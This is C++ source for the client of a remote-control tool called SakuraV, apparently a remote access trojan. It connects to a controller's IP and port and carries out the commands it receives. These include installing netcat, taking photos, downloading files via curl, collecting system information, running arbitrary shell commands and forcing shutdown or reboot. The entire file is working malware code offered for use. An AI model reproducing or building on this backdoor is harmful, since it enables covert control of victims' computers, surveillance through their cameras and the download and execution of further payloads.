/* 这是 SakuraV 远控实现代码喵 作者：Commmkom */

#include "SakuraV.h"
#include "ClientNeed.h"
using namespace std;



void start_connect() {
	// 初始化WS
	WSADATA ws;
	int r = WSAStartup(MAKEWORD(2, 2), &ws);
	if (r != 0) {
		cout << "StartFailed" << endl;
		return;
		//错误处理
	}
	// 创建Socket
	SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
	if (sock == INVALID_SOCKET) {
		cout << WSAGetLastError();
		return;
		//错误处理
	}
	cout << "socket created" << endl;
	// 准备连接信息
	sockaddr_in addr = {};
	addr.sin_family = AF_INET;
	addr.sin_port = htons(atoi(SakuraV_info::control_port.c_str()));
	inet_pton(AF_INET, SakuraV_info::control_ip.c_str(), &addr.sin_addr);
	int c = connect(sock, (sockaddr*)&addr, sizeof(addr));
	if (c == SOCKET_ERROR) {
		cout << WSAGetLastError();
		//清理
		closesocket(sock);
		WSACleanup();
		return;
		//错误处理
	}
	while (true) {
		string command;
		int i = RecvFrame(sock, command);
		if (i < 0) {
			cout << WSAGetLastError() << endl;
			return;
		}
		else if (i > 0) {
			if (command == "nc_install") {
				int result = nc_Install();
				SendFrame(sock, result == 0 ? "0" : "1");
			}
			// 使用nc传输文件
			if (command == "takephoto-nc") {
				int result = TakePhoto();
				if (result == 0) {
					SendFrame(sock, "photo taken");
					// 发送照片文件
					// 发送照片文件 （未实现）
					
				}
				else {
					SendFrame(sock, "failed to take photo");
				}
				
			}
			// 下载命令
			else if (command == "curl") {
				string recv;
				SendFrame(sock, "curl command");
				RecvFrame(sock, recv);
				recv = "curl -O " + recv;
				std::string output = CommandRun(recv);
				SendFrame(sock, output);
			}
			// 系统配置查看命令
			else if (command == "systeminfo") {
				string info = CommandRun("systeminfo");
				SendFrame(sock, info);
			}
			// 控制端执行命令
			else if (command == "cmd") {
				string recv;
				SendFrame(sock, "cmd command");
				RecvFrame(sock, recv);
				std::string output = CommandRun(recv);
					if (output.empty()) {
						output = "No result";
					}
				SendFrame(sock, output);
			}
			// 关机和重启命令
			else if (command == "poweroff") {
				SendFrame(sock, "shutdown");
				system("shutdown -s -f");
			}
			else if (command == "reboot") {
				SendFrame(sock, "reboot");
				system("shutdown -r -f");
			}
			else {
				cout << "未知命令" << endl;
			}
		}
	}
}